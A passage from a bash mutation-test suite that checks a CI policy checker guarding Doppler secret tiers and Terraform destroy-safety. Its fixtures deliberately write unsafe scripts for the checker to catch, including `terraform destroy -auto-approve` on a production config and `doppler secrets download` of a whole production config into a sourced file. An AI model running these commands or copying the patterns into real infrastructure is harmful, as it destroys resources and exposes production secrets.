# deleted). The pair assertion is all-or-none — a half-set pair authenticates as nobody.
MUTDIR="$(fixcopy g1-k4)"; assert_fixture_dir "$MUTDIR"
if mutate g1-k4-half-set-pair "$MUTDIR/tree/apps/web-platform/scripts/bootstrap-live-verify.sh" 1 '/doppler secrets get TF_STATE_AWS_SECRET_ACCESS_KEY/d'; then
  fixcensus "$MUTDIR" "$T/mut/g1-k4.tsv" ""
  mutant_red g1-k4-half-set-pair wf_row "$T/mut/g1-k4.tsv" "G1k:"
  g1k_cause g1-k4-half-set-pair "$T/mut/g1-k4.tsv" "no Tier-B leg for AWS_SECRET_ACCESS_KEY"
fi
# Row k5 — HARNESS: the limb's classification key (the `terraform` invocation token) removed from
# a copy of the checker. Nothing classifies, the floor assertion on the two known files fails.
MUTDIR="$(fixcopy g1-k5)"; assert_fixture_dir "$MUTDIR"
cp "$T/ipt.py" "$T/ipt-g1-k5.py" || { printf 'FAIL SETUP: g1-k5 checker copy\n' >&2; exit 1; }
if mutate g1-k5-classification-key-removed "$T/ipt-g1-k5.py" 2 's/^SH_TF = re\.compile.*$/SH_TF = re.compile(r"NOSUCHTOKEN")/'; then
  python3 "$T/ipt-g1-k5.py" "$MUTDIR/tree/.github" "$MUTDIR/tree" "" "$MUTDIR/base" > "$T/mut/g1-k5.tsv" 2> "$T/mut/g1-k5.tsv.err"
  mutant_red g1-k5-classification-key-removed wf_row "$T/mut/g1-k5.tsv" "G1k:"
fi
# Row k6 — READ-ONLY CONTROL: a `.sh` reading the bare AWS_* pair from prd_terraform but whose
# only terraform verb is a READ (`plan`). The exemption is load-bearing: without it the pair
# check would red every read-only script.
MUTDIR="$(fixcopy g1-k6)"; assert_fixture_dir "$MUTDIR"
printf '#!/usr/bin/env bash\nset -euo pipefail\nAWS_ACCESS_KEY_ID=$(doppler secrets get AWS_ACCESS_KEY_ID -p soleur -c prd_terraform --plain)\nAWS_SECRET_ACCESS_KEY=$(doppler secrets get AWS_SECRET_ACCESS_KEY -p soleur -c prd_terraform --plain)\nexport AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY\nterraform plan -refresh=false -input=false\n' > "$MUTDIR/tree/scripts/zz-readonly.sh"
if fixture_written g1-k6-read-only-terraform "$MUTDIR/tree/scripts/zz-readonly.sh"; then
  fixcensus "$MUTDIR" "$T/mut/g1-k6.tsv" ""
  if grep -q "^ok$(printf '\t')G1k: " "$T/mut/g1-k6.tsv"; then
    pass "M-g1-k6-read-only-exempt: a .sh with a prd_terraform AWS_* read but only a READ terraform verb (plan) is EXEMPT — the exemption is load-bearing"
  else
    fail "M-g1-k6-read-only-exempt: a read-only .sh was censused as a state-writer" "$(grep G1k "$T/mut/g1-k6.tsv" | cut -c1-240)"
  fi
fi
# Row k7 — COMPLIANT CONTROL: the fixture's two `.sh` state-writers (both TF_STATE_AWS_* legs +
# terraform apply) stay GREEN on the unmutated control.
if grep -q "^ok$(printf '\t')G1k: " "$T/control.tsv"; then
  pass "M-g1-k7-compliant-writers: both fixture .sh state-writers (TF_STATE_AWS_* legs + terraform apply) are ACCEPTED by G1k"
else
  fail "M-g1-k7-compliant-writers: G1k refused the compliant fixture scripts" "$(grep G1k "$T/control.tsv" | cut -c1-240)"
fi
# Row k8 — VERB-SET WINDOW: the same buggy pair shape but the write invocation is
# `terraform destroy` — a state write (the rehearsal workflows run destroy against a Tier-B root
# for exactly that reason) that a verb set of apply/import/taint does not classify.
MUTDIR="$(fixcopy g1-k8)"; assert_fixture_dir "$MUTDIR"
printf '#!/usr/bin/env bash\nset -euo pipefail\nexport AWS_ACCESS_KEY_ID="$(doppler secrets get AWS_ACCESS_KEY_ID -p soleur -c prd_terraform --plain)"\nexport AWS_SECRET_ACCESS_KEY="$(doppler secrets get AWS_SECRET_ACCESS_KEY -p soleur -c prd_terraform --plain)"\nterraform destroy -auto-approve -input=false\n' > "$MUTDIR/tree/scripts/zz-destroy.sh"
if fixture_written g1-k8-destroy-verb "$MUTDIR/tree/scripts/zz-destroy.sh"; then
  fixcensus "$MUTDIR" "$T/mut/g1-k8.tsv" ""
  mutant_red g1-k8-destroy-verb wf_row "$T/mut/g1-k8.tsv" "G1k:"
  g1k_cause g1-k8-destroy-verb "$T/mut/g1-k8.tsv" "scripts/zz-destroy.sh"
fi
# Row k9 — RUN-INJECTION: the pair never touches a `secrets get`; a `doppler run` leg resolving
# to prd_terraform with no --name-transformer env-injects the bare read-only pair into the
# state-writing terraform it wraps.
MUTDIR="$(fixcopy g1-k9)"; assert_fixture_dir "$MUTDIR"
printf '#!/usr/bin/env bash\nset -euo pipefail\ndoppler run -p soleur -c prd_terraform -- terraform apply -input=false -auto-approve\n' > "$MUTDIR/tree/scripts/zz-run-inject.sh"
if fixture_written g1-k9-run-inject-prd-tf "$MUTDIR/tree/scripts/zz-run-inject.sh"; then
  fixcensus "$MUTDIR" "$T/mut/g1-k9.tsv" ""
  mutant_red g1-k9-run-inject-prd-tf wf_row "$T/mut/g1-k9.tsv" "G1k:"
  g1k_cause g1-k9-run-inject-prd-tf "$T/mut/g1-k9.tsv" "env-injects the read-only"
fi
# Row k10 — DOWNLOAD: `doppler secrets download` emits the whole config — pair included — into a
# file the writer then sources; no per-name `secrets get` leg exists for the name check to see.
MUTDIR="$(fixcopy g1-k10)"; assert_fixture_dir "$MUTDIR"
printf '#!/usr/bin/env bash\nset -euo pipefail\ndoppler secrets download -p soleur -c prd_terraform --format env > .tfenv\nset -a; . ./.tfenv; set +a\nterraform apply -input=false -auto-approve\n' > "$MUTDIR/tree/scripts/zz-download.sh"
if fixture_written g1-k10-secrets-download "$MUTDIR/tree/scripts/zz-download.sh"; then
  fixcensus "$MUTDIR" "$T/mut/g1-k10.tsv" ""
  mutant_red g1-k10-secrets-download wf_row "$T/mut/g1-k10.tsv" "G1k:"
  g1k_cause g1-k10-secrets-download "$T/mut/g1-k10.tsv" "emits the read-only"
fi

# Each G4e row also asserts its CAUSE on the detail line (#9360 review): a later fixture edit
# that reds the row for a different reason (YAML that no longer parses, a deleted read) would
# otherwise keep the row "RED" while testing nothing it names.
g4e_cause() { # <name> <tsv> <detail substring>
  local d; d="$(awk -F'\t' 'index($2, "G4e:") == 1 { print $3 }' "$2")"
  case "$d" in
    *"$3"*) pass "M-$1: G4e reds for its named cause ($3)" ;;
    *) fail "M-$1: G4e's detail does not carry its named cause" "want [$3] got [${d:0:200}]" ;;
  esac
}
g4e_row() { # <name> <expected-diff-lines> <sed -E program> <cause substring>
  MUTDIR="$(fixcopy "$1")"; assert_fixture_dir "$MUTDIR"
  if mutate "$1" "$MUTDIR/tree/.github/workflows/appkey.yml" "$2" "$3"; then
    fixcensus "$MUTDIR" "$T/mut/$1.tsv" ""
    mutant_red "$1" wf_row "$T/mut/$1.tsv" "G4e:"
    g4e_cause "$1" "$T/mut/$1.tsv" "$4"
  fi
}
# ── Guard 4 row e ────────────────────────────────────────────────────────────────────
# Row e1 — DELETE the sentinel guard, leave the rationale comment behind. This is the
# realistic regression: someone removes the `if`, the comment above it survives the edit,
# and a raw-text census reads the sentinel name out of the COMMENT and stays green.
MUTDIR="$(fixcopy g4-e1)"; assert_fixture_dir "$MUTDIR"
if mutate g4-e1-guard-deleted "$MUTDIR/tree/.github/workflows/appkey.yml" 1 '/^          if \[\[ "\$PEM" == EVICTED_SEE_ADR_241 \]\]; then$/d'; then
  fixcensus "$MUTDIR" "$T/mut/g4-e1.tsv" ""
  mutant_red g4-e1-guard-deleted wf_row "$T/mut/g4-e1.tsv" "G4e:"
  g4e_cause g4-e1-guard-deleted "$T/mut/g4-e1.tsv" "guard=False verdict=True"
fi
# Row e2 — keep the guard, drop the VERDICT word from the message. The job still fails
# closed, so nothing breaks; the operator just gets a message they cannot grep for, which is
# the whole reason this refusal exists rather than relying on `openssl rsa -check`.
MUTDIR="$(fixcopy g4-e2)"; assert_fixture_dir "$MUTDIR"
if mutate g4-e2-verdict-dropped "$MUTDIR/tree/.github/workflows/appkey.yml" 2 's/verdict=legacy_app_key_evicted the key/the key/'; then
  fixcensus "$MUTDIR" "$T/mut/g4-e2.tsv" ""
  mutant_red g4-e2-verdict-dropped wf_row "$T/mut/g4-e2.tsv" "G4e:"
  g4e_cause g4-e2-verdict-dropped "$T/mut/g4-e2.tsv" "guard=True verdict=False"
fi
# e3 — a SECOND compliant reader, refusal included: only the exact pin (2 != 1) can red it.
g4e_row g4-e3-second-reader 1 '$a\      - run: PEM=$(doppler secrets get GITHUB_APP_PRIVATE_KEY --plain); if [[ "$PEM" == EVICTED_SEE_ADR_241 ]]; then echo "::error::verdict=legacy_app_key_evicted"; exit 1; fi' "sites=2 missing=[] tierb=[]"
# e3b — a second fetch INSIDE the one guarded step: the pin counts reads, not steps.
g4e_row g4-e3b-second-read-same-step 1 '/^          echo "\$PEM" > \/dev\/null$/a\          PEM2=$(doppler secrets get GITHUB_APP_PRIVATE_KEY --plain)' "sites=2 missing=[] tierb=[]"
# e3c — a second reader spelled flag-first with a quoted name: the widened matcher sees it.
g4e_row g4-e3c-flag-first-quoted 1 '$a\      - run: PEM=$(doppler -p soleur secrets get --plain "GITHUB_APP_PRIVATE_KEY"); if [[ "$PEM" == EVICTED_SEE_ADR_241 ]]; then echo "::error::verdict=legacy_app_key_evicted"; exit 1; fi' "sites=2 missing=[]"
# e4 family — the one compliant reader moves into a Tier-B job; count and refusal unchanged, so
# only the tier clause can red it. One row per form `environment:` can take.
g4e_row g4-e4-tier-b-reader 1 '/^    runs-on: ubuntu-24.04$/a\    environment: infra-privileged' "sites=1 missing=[] tierb=['workflows/appkey.yml::mint']"
g4e_row g4-e4m-mapping-form 2 '/^    runs-on: ubuntu-24.04$/a\    environment:\n      name: infra-privileged' "sites=1 missing=[] tierb=['workflows/appkey.yml::mint']"
g4e_row g4-e4x-unresolvable-expression 1 '/^    runs-on: ubuntu-24.04$/a\    environment: ${{ inputs.target }}' "sites=1 missing=[] tierb=['workflows/appkey.yml::mint']"
g4e_row g4-e4c-case-variant 1 '/^    runs-on: ubuntu-24.04$/a\    environment: Infra-Privileged' "sites=1 missing=[] tierb=['workflows/appkey.yml::mint']"
# e5 — the row's own dispatch: delete the only read, so it examines 0 sites. The exact pin is
# the anti-vacuity floor (0 != 1).
g4e_row g4-e5-no-reader 1 '/^          PEM=\$\(doppler secrets get GITHUB_APP_PRIVATE_KEY/d' "sites=0"
# e6 — the one read moves into a COMPOSITE called from a Tier-B job: the composite takes its
# caller's environment.
MUTDIR="$(fixcopy g4-e6)"; assert_fixture_dir "$MUTDIR"
mkdir -p "$MUTDIR/tree/.github/actions/appkey-mint" || { printf 'FAIL SETUP: g4-e6 mkdir\n' >&2; exit 1; }
cat > "$MUTDIR/tree/.github/actions/appkey-mint/action.yml" <<'YAML'
name: fixture app key composite
runs:
  using: composite
  steps:
    - shell: bash
      run: |
        PEM=$(doppler secrets get GITHUB_APP_PRIVATE_KEY --plain -p soleur -c prd_terraform)
        if [[ "$PEM" == EVICTED_SEE_ADR_241 ]]; then
          echo "::error::verdict=legacy_app_key_evicted the key was evicted"
          exit 1
        fi
YAML
if fixture_written g4-e6-composite "$MUTDIR/tree/.github/actions/appkey-mint/action.yml" \
   && mutate g4-e6-composite-from-tier-b "$MUTDIR/tree/.github/workflows/appkey.yml" 4 \
        's/^          PEM=\$\(doppler secrets get GITHUB_APP_PRIVATE_KEY.*$/          PEM=unused/; /^    runs-on: ubuntu-24.04$/a\    environment: infra-privileged
/^    steps:$/a\      - uses: ./.github/actions/appkey-mint'; then
  fixcensus "$MUTDIR" "$T/mut/g4-e6.tsv" ""
  mutant_red g4-e6-composite-from-tier-b wf_row "$T/mut/g4-e6.tsv" "G4e:"
  g4e_cause g4-e6-composite-from-tier-b "$T/mut/g4-e6.tsv" "via workflows/appkey.yml::mint"
fi

# ── Guard 2 ──────────────────────────────────────────────────────────────────────────
# Row 1 — remove --preserve-env from the tf-var `doppler run` in the Tier-B apply job.
MUTDIR="$(fixcopy g2-1)"; assert_fixture_dir "$MUTDIR"
if mutate g2-1-flag-removed "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 2 's/doppler run --preserve-env -p soleur -c prd_terraform --name-transformer/doppler run -p soleur -c prd_terraform --name-transformer/'; then
  fixcensus "$MUTDIR" "$T/mut/g2-1.tsv" ""
  mutant_red g2-1-flag-removed wf_row "$T/mut/g2-1.tsv" "G2a:"
fi
# Row 2 — a compliant first `doppler run`, then a SECOND one in the SAME step without the flag.
MUTDIR="$(fixcopy g2-2)"; assert_fixture_dir "$MUTDIR"
if mutate g2-2-second-run-no-flag "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '/^          bash scripts\/tierb-helper\.sh$/a\          doppler run -p soleur -c prd_terraform -- terraform output -raw x'; then
  fixcensus "$MUTDIR" "$T/mut/g2-2.tsv" ""
  mutant_red g2-2-second-run-no-flag wf_row "$T/mut/g2-2.tsv" "G2a:"
fi
# Row 2b (#12742 R3) — a SECOND `doppler run` behind a `timeout N` prefix, without the flag. CMD_POS must
# read `timeout 90 doppler run` as a command, or every time-bounded leg escapes the census.
MUTDIR="$(fixcopy g2-2b)"; assert_fixture_dir "$MUTDIR"
if mutate g2-2b-timeout-prefixed-run-no-flag "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '/^          bash scripts\/tierb-helper\.sh$/a\          OUT="$(timeout 90 doppler run -p soleur -c prd_terraform -- terraform output -raw x)"'; then
  fixcensus "$MUTDIR" "$T/mut/g2-2b.tsv" ""
  mutant_red g2-2b-timeout-prefixed-run-no-flag wf_row "$T/mut/g2-2b.tsv" "G2a:"
fi
# Rows 2c-2g (#12742 round 2) — G2a fails closed on the PREFIX: a flagless `doppler run` behind any wrapper CMD_POS
# does not list (timeout options, a unit-suffixed duration, `env -u`, a quoted command substitution) still reds.
g2_prefix_row() { # <name> <the added run line>
  MUTDIR="$(fixcopy "$1")"; assert_fixture_dir "$MUTDIR"
  if mutate "$1" "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 "/^          bash scripts\/tierb-helper\.sh\$/a\\          $2"; then
    fixcensus "$MUTDIR" "$T/mut/$1.tsv" ""
    mutant_red "$1" wf_row "$T/mut/$1.tsv" "G2a:"
  fi
}
g2_prefix_row g2-2c-timeout-kill-after-no-flag 'timeout -k 5 90 doppler run -p soleur -c prd_terraform -- terraform output -raw x'
g2_prefix_row g2-2d-timeout-preserve-status-no-flag 'timeout --preserve-status 90 doppler run -p soleur -c prd_terraform -- terraform output -raw x'
g2_prefix_row g2-2e-timeout-1m30s-no-flag 'timeout 1m30s doppler run -p soleur -c prd_terraform -- terraform output -raw x'
g2_prefix_row g2-2f-env-unset-no-flag 'env -u X doppler run -p soleur -c prd_terraform -- terraform output -raw x'
g2_prefix_row g2-2g-quoted-substitution-no-flag 'OUT="$(timeout -k 5 90 doppler run -p soleur -c prd_terraform -- terraform output -raw x)"'
# Row 2h (control, must stay GREEN): `doppler run` inside quoted operator prose (a message variable, a case-arm echo)
# is data, so the fail-closed prefix rule neither reds G2a nor counts it as an invocation.
MUTDIR="$(fixcopy g2-2h)"; assert_fixture_dir "$MUTDIR"
if mutate g2-2h-quoted-prose-stays-data "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 2 '/^          bash scripts\/tierb-helper\.sh$/a\          LEVER="route back: doppler run -p soleur -c prd_terraform -- terraform output -raw x"\n          case 1 in 5) echo "read '"'"'doppler run -p soleur -c prd -- y'"'"' first" ;; esac'; then
  fixcensus "$MUTDIR" "$T/mut/g2-2h.tsv" ""
  _g2n() { grep -oE '^ok	G2a: .*\[[0-9]+ invocations' "$1" | grep -oE '[0-9]+ invocations'; }
  if [ -n "$(_g2n "$T/control.tsv")" ] && [ "$(_g2n "$T/mut/g2-2h.tsv")" = "$(_g2n "$T/control.tsv")" ]; then
    pass "M-g2-2h-quoted-prose: quoted operator prose naming \`doppler run\` stays data (G2a green, invocation count unchanged)"
  else
    fail "M-g2-2h-quoted-prose: G2a read quoted prose as an invocation" "$(grep G2a "$T/mut/g2-2h.tsv" | cut -c1-240)"
  fi
fi
# Row 3 — the flag removed from a `doppler run` inside the script a Tier-B job invokes by
# `bash scripts/<x>.sh`. A census that skips script indirection stays green here.
MUTDIR="$(fixcopy g2-3)"; assert_fixture_dir "$MUTDIR"
if mutate g2-3-script-indirection "$MUTDIR/tree/scripts/tierb-helper.sh" 2 's/doppler run --preserve-env=TF_VAR_hcloud_token /doppler run /'; then
  fixcensus "$MUTDIR" "$T/mut/g2-3.tsv" ""
  mutant_red g2-3-script-indirection wf_row "$T/mut/g2-3.tsv" "G2a:"
fi
# Row 4 — REORDER: the loader step moved AFTER the first Terraform step. Its exports then land in
# $GITHUB_ENV for steps that have already run, and the Terraform step reads Tier-A values.
MUTDIR="$(fixcopy g2-4)"; assert_fixture_dir "$MUTDIR"
python3 - "$MUTDIR/tree/.github/workflows/tierb-apply.yml" <<'PYMUT'
import sys, re
p = sys.argv[1]
t = open(p).read()
m = re.search(r"      - uses: \./\.github/actions/infra-credentials\n(?:        .*\n)+", t)
block = m.group(0)
open(p, "w").write(t.replace(block, "") + block)
PYMUT
_g24_moved=0
if ! diff -q "$FIX/tree/.github/workflows/tierb-apply.yml" "$MUTDIR/tree/.github/workflows/tierb-apply.yml" >/dev/null 2>&1; then
  _g24_moved=1; MUTANTS_RUN=$((MUTANTS_RUN + 1))
  pass "M-g2-4-loader-after-terraform: the loader step moved to the end of the job (md5 $(md5sum < "$MUTDIR/tree/.github/workflows/tierb-apply.yml" | cut -c1-8))"
else
  fail "M-g2-4-loader-after-terraform: the reorder did not land"
fi
if [ "$_g24_moved" -eq 1 ]; then
  fixcensus "$MUTDIR" "$T/mut/g2-4.tsv" ""
  mutant_red g2-4-loader-after-terraform wf_row "$T/mut/g2-4.tsv" "G2c:"
fi

# ── Guard 4 — the U1 guard. See the header: these two addresses are the LIVE App identity. ──
# Row 1 — a misspelled `from` address. Terraform then plans a plain DESTROY of the real resource,
# because the resource block is gone and no `removed` block claims it.
MUTDIR="$(fixcopy g4-1)"; assert_fixture_dir "$MUTDIR"
if mutate g4-1-misspelled-from "$MUTDIR/tree/apps/web-platform/infra/github-app.tf" 2 's/from = doppler_secret\.github_app_private_key$/from = doppler_secret.github_app_privatekey/'; then
  fixcensus "$MUTDIR" "$T/mut/g4-1.tsv" ""
  mutant_red g4-1-misspelled-from wf_row "$T/mut/g4-1.tsv" "G4c:"
fi
# Row 2 — `lifecycle { destroy = false }` dropped from one `removed` block: the forget becomes a
# DELETE outright.
MUTDIR="$(fixcopy g4-2)"; assert_fixture_dir "$MUTDIR"
if mutate g4-2-destroy-guard-dropped "$MUTDIR/tree/apps/web-platform/infra/git-data-root-key/access.tf" 1 '0,/^    destroy = false$/{/^    destroy = false$/d}'; then
  fixcensus "$MUTDIR" "$T/mut/g4-2.tsv" ""
  mutant_red g4-2-destroy-guard-dropped wf_row "$T/mut/g4-2.tsv" "G4a:"
fi
# Row 3 — a resource block the BASE ref declares, deleted at HEAD with no `removed` block added.
MUTDIR="$(fixcopy g4-3)"; assert_fixture_dir "$MUTDIR"
if mutate g4-3-resource-deleted-unclaimed "$MUTDIR/base/apps/web-platform/infra/github-app.tf" 5 '$a\resource "doppler_secret" "github_app_webhook_secret" {\n  project = "soleur"\n  config  = "prd"\n  name    = "GITHUB_APP_WEBHOOK_SECRET"\n}'; then
  fixcensus "$MUTDIR" "$T/mut/g4-3.tsv" ""
  mutant_red g4-3-resource-deleted-unclaimed wf_row "$T/mut/g4-3.tsv" "G4c:"
fi
# Row 4 — the `-target=` line deleted while the `removed` block stays. A `removed` block is planned
# ONLY when its address is targeted, so the forget never applies and the resource is orphaned
# under management — the next untargeted apply destroys it.
MUTDIR="$(fixcopy g4-4)"; assert_fixture_dir "$MUTDIR"
if mutate g4-4-target-line-deleted "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '/^              -target=doppler_secret\.github_app_private_key \\$/d'; then
  fixcensus "$MUTDIR" "$T/mut/g4-4.tsv" ""
  mutant_red g4-4-target-line-deleted wf_row "$T/mut/g4-4.tsv" "G4b:"
fi
# Row 5 — a `removed` address absent from the operator's pasted `terraform state list` (AC2c).
MUTDIR="$(fixcopy g4-5)"; assert_fixture_dir "$MUTDIR"
grep -v '^doppler_secret\.github_app_private_key$' "$FIX/state-list-complete.txt" > "$MUTDIR/state-list-short.txt"
if fixture_written g4-5-address-absent-from-state "$MUTDIR/state-list-short.txt"; then
  fixcensus "$MUTDIR" "$T/mut/g4-5.tsv" "$MUTDIR/state-list-short.txt"
  mutant_red g4-5-address-absent-from-state wf_row "$T/mut/g4-5.tsv" "G4d:"
fi
# Row 6 — ACCEPT arm of the intended-destroy allowance (#8714): the base declares a listed address,
# HEAD deletes it, and the apply still targets it bare. G4c must stay GREEN, or the allowance is
# unusable and the only way through is a `removed { destroy = false }` that leaves the value live.
MUTDIR="$(fixcopy g4-6)"; assert_fixture_dir "$MUTDIR"
if mutate g4-6-intended-destroy-base "$MUTDIR/base/apps/web-platform/infra/github-app.tf" 5 '$a\resource "doppler_secret" "ghcr_read_token" {\n  project = "soleur"\n  config  = "prd"\n  name    = "GHCR_READ_TOKEN"\n}' \
   && mutate g4-6-intended-destroy-target "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 1 '/^              -target=doppler_secret\.github_app_private_key \\$/a\              -target=doppler_secret.ghcr_read_token \\'; then
  fixcensus "$MUTDIR" "$T/mut/g4-6.tsv" ""
  if wf_row "$T/mut/g4-6.tsv" "G4c:"; then pass "M-g4-6-intended-destroy-targeted: a listed, bare-targeted deletion is ACCEPTED by G4c"
  else fail "M-g4-6-intended-destroy-targeted: G4c refused a listed, bare-targeted deletion" "$(grep G4c "$T/mut/g4-6.tsv" | cut -c1-240)"; fi
fi
# Row 7 — the same listed deletion with NO `-target=` line: the delete is never planned, so G4c RED.
MUTDIR="$(fixcopy g4-7)"; assert_fixture_dir "$MUTDIR"
if mutate g4-7-intended-destroy-untargeted "$MUTDIR/base/apps/web-platform/infra/github-app.tf" 5 '$a\resource "doppler_secret" "ghcr_read_token" {\n  project = "soleur"\n  config  = "prd"\n  name    = "GHCR_READ_TOKEN"\n}'; then
  fixcensus "$MUTDIR" "$T/mut/g4-7.tsv" ""
  mutant_red g4-7-intended-destroy-untargeted wf_row "$T/mut/g4-7.tsv" "G4c:"
fi

# Row 8 — ACCEPT arm of the retired-state-absent allowance (#8285 PR B): the base declares a listed address, HEAD deletes
# it, and no job targets it. G4c must stay GREEN, or deleting a count-gated throwaway whose teardown already destroyed it
# has no sanctioned path. Its REFUSAL arm is row 3 (an unlisted deletion with no `removed` block stays RED).
MUTDIR="$(fixcopy g4-8)"; assert_fixture_dir "$MUTDIR"
if mutate g4-8-retired-absent-base "$MUTDIR/base/apps/web-platform/infra/github-app.tf" 3 '$a\resource "hcloud_server" "inngest_backstop_wipe" {\n  name = "x"\n}'; then
  fixcensus "$MUTDIR" "$T/mut/g4-8.tsv" ""
  if wf_row "$T/mut/g4-8.tsv" "G4c:"; then pass "M-g4-8-retired-state-absent: a listed, untargeted deletion is ACCEPTED by G4c"
  else fail "M-g4-8-retired-state-absent: G4c refused a listed, untargeted deletion" "$(grep G4c "$T/mut/g4-8.tsv" | cut -c1-240)"; fi
fi

# Row 9 — REFUSAL arm of the retired-state-absent allowance: the same listed deletion, but a PLAN step still
# `-target`s the address (the dispatch jobs target on a plan step and apply the saved plan, which an apply-body scan
# cannot see). The allowance must not be honoured, so G4c goes RED.
MUTDIR="$(fixcopy g4-9)"; assert_fixture_dir "$MUTDIR"
if mutate g4-9-retired-absent-base "$MUTDIR/base/apps/web-platform/infra/github-app.tf" 3 '$a\resource "hcloud_server" "inngest_backstop_wipe" {\n  name = "x"\n}' \
   && mutate g4-9-plan-step-target "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 3 '/^          bash scripts\/tierb-helper\.sh$/a\      - name: Terraform plan\n        run: |\n          terraform plan -input=false -out=tfplan -target=hcloud_server.inngest_backstop_wipe'; then
  fixcensus "$MUTDIR" "$T/mut/g4-9.tsv" ""
  mutant_red g4-9-listed-but-targeted-on-a-plan-step wf_row "$T/mut/g4-9.tsv" "G4c:"
fi
# Row 10 — a PROTECTED address placed in RETIRED_STATE_ABSENT trips G4f. The allowance lives in the checker, so the
# mutant is a copy of the checker with the App identity added to the dict.
MUTDIR="$(fixcopy g4-10)"; assert_fixture_dir "$MUTDIR"
cp "$T/ipt.py" "$T/ipt-g4-10.py" || { printf 'FAIL SETUP: g4-10 checker copy\n' >&2; exit 1; }
if mutate g4-10-protected-in-allowance "$T/ipt-g4-10.py" 1 's/^(        )("hcloud_server\.inngest_backstop_wipe": ".*)$/\1"doppler_secret.github_app_id": "x",\n\1\2/'; then
  python3 "$T/ipt-g4-10.py" "$MUTDIR/tree/.github" "$MUTDIR/tree" "" "$MUTDIR/base" > "$T/mut/g4-10.tsv" 2> "$T/mut/g4-10.tsv.err"
  mutant_red g4-10-protected-in-allowance wf_row "$T/mut/g4-10.tsv" "G4f:"
fi
# Row 12 — a SOLE-COPY live store (the Inngest LUKS volume) placed in the allowance trips G4f, like the App identity.
MUTDIR="$(fixcopy g4-12)"; assert_fixture_dir "$MUTDIR"
cp "$T/ipt.py" "$T/ipt-g4-12.py" || { printf 'FAIL SETUP: g4-12 checker copy\n' >&2; exit 1; }
if mutate g4-12-live-store-in-allowance "$T/ipt-g4-12.py" 1 's/^(        )("hcloud_server\.inngest_backstop_wipe": ".*)$/\1"hcloud_volume.inngest_redis_luks": "x",\n\1\2/'; then
  python3 "$T/ipt-g4-12.py" "$MUTDIR/tree/.github" "$MUTDIR/tree" "" "$MUTDIR/base" > "$T/mut/g4-12.tsv" 2> "$T/mut/g4-12.tsv.err"
  mutant_red g4-12-live-store-in-allowance wf_row "$T/mut/g4-12.tsv" "G4f:"
fi
# Row 15 — a PROTECTED address placed in INTENDED_DESTROYS trips G4f too (#12158, TDR-2): rows 10 and 12 drive only the
# other dict. The edit is anchored on the dict's opening line, so it lands whatever entries the dict holds.
MUTDIR="$(fixcopy g4-15)"; assert_fixture_dir "$MUTDIR"
cp "$T/ipt.py" "$T/ipt-g4-15.py" || { printf 'FAIL SETUP: g4-15 checker copy\n' >&2; exit 1; }
if mutate g4-15-protected-in-intended-destroys "$T/ipt-g4-15.py" 1 '/^INTENDED_DESTROYS = \{$/{n;s/$/\n        "doppler_project.inngest": "x",/}'; then
  python3 "$T/ipt-g4-15.py" "$MUTDIR/tree/.github" "$MUTDIR/tree" "" "$MUTDIR/base" > "$T/mut/g4-15.tsv" 2> "$T/mut/g4-15.tsv.err"
  mutant_red g4-15-protected-in-intended-destroys wf_row "$T/mut/g4-15.tsv" "G4f:"
fi
# Rows 13 and 14 — the two other spellings ANY_TARGET reads on a plan step: the space form `-target ADDR` and `-replace=ADDR`.
# Row 9 drives only `-target=`; dropping either alternative from the regex left the suite green.
for _spelling in "13:-target hcloud_server.inngest_backstop_wipe" "14:-replace=hcloud_server.inngest_backstop_wipe"; do
  _n="${_spelling%%:*}"; _arg="${_spelling#*:}"
  MUTDIR="$(fixcopy g4-$_n)"; assert_fixture_dir "$MUTDIR"
  if mutate g4-$_n-retired-absent-base "$MUTDIR/base/apps/web-platform/infra/github-app.tf" 3 '$a\resource "hcloud_server" "inngest_backstop_wipe" {\n  name = "x"\n}' \
     && mutate g4-$_n-plan-step-spelling "$MUTDIR/tree/.github/workflows/tierb-apply.yml" 3 '/^          bash scripts\/tierb-helper\.sh$/a\      - name: Terraform plan\n        run: |\n          terraform plan -input=false -out=tfplan '"$_arg"; then
    fixcensus "$MUTDIR" "$T/mut/g4-$_n.tsv" ""
    mutant_red g4-$_n-listed-but-targeted-by-spelling wf_row "$T/mut/g4-$_n.tsv" "G4c:"
  fi
done
# Row 11 — an allowance entry that HEAD declares again (re-declare, then delete, would ride it): G4g RED.
MUTDIR="$(fixcopy g4-11)"; assert_fixture_dir "$MUTDIR"
if mutate g4-11-redeclared "$MUTDIR/tree/apps/web-platform/infra/github-app.tf" 3 '$a\resource "hcloud_server" "inngest_backstop_wipe" {\n  name = "x"\n}'; then
  fixcensus "$MUTDIR" "$T/mut/g4-11.tsv" ""
  mutant_red g4-11-allowance-entry-redeclared wf_row "$T/mut/g4-11.tsv" "G4g:"
fi

# ── G4h (#9879): no `removed` / `moved` block over a sole-copy address ───────────────────────────────────────────────
# MUST-PASS arm first: the compliant fixture carries the two App-identity forget-only `removed` blocks (github-app.tf)
# and a benign `moved` block (placement-group.tf), and G4h and G4h2 stay green on all of them.
_g4h_ctl="$(sed -n 's/^IPT_G4H=//p' "$T/control.tsv.err" | tail -1)"
if grep -q 'from = doppler_secret.github_app_id' "$FIX/tree/apps/web-platform/infra/github-app.tf" \
   && grep -q 'from = doppler_secret.github_app_private_key' "$FIX/tree/apps/web-platform/infra/github-app.tf" \
   && wf_row "$T/control.tsv" "G4h:" && wf_row "$T/control.tsv" "G4h2:" \
   && grep -q "^ok$(printf '\t')G4h: " "$T/control.tsv" && grep -q "^ok$(printf '\t')G4h2: " "$T/control.tsv" \
   && case "$_g4h_ctl" in "removed:6 moved:1 probe:1 hits:0") true ;; *) false ;; esac; then
  pass "M-g4h-must-pass: the App-identity forget-only removed blocks and a benign moved block stay green on G4h and G4h2 ($_g4h_ctl)"
else
  fail "M-g4h-must-pass: G4h/G4h2 refused the App-identity forget-only blocks or a benign moved block, or the collector counts drifted" "ipt=$_g4h_ctl $(grep -E 'G4h' "$T/control.tsv" | cut -c1-200)"
fi
# Row 1 — a `removed` block forgetting the Inngest LUKS volume: its pins stop applying and the volume lives on unprotected.
MUTDIR="$(fixcopy g4h-1)"; assert_fixture_dir "$MUTDIR"
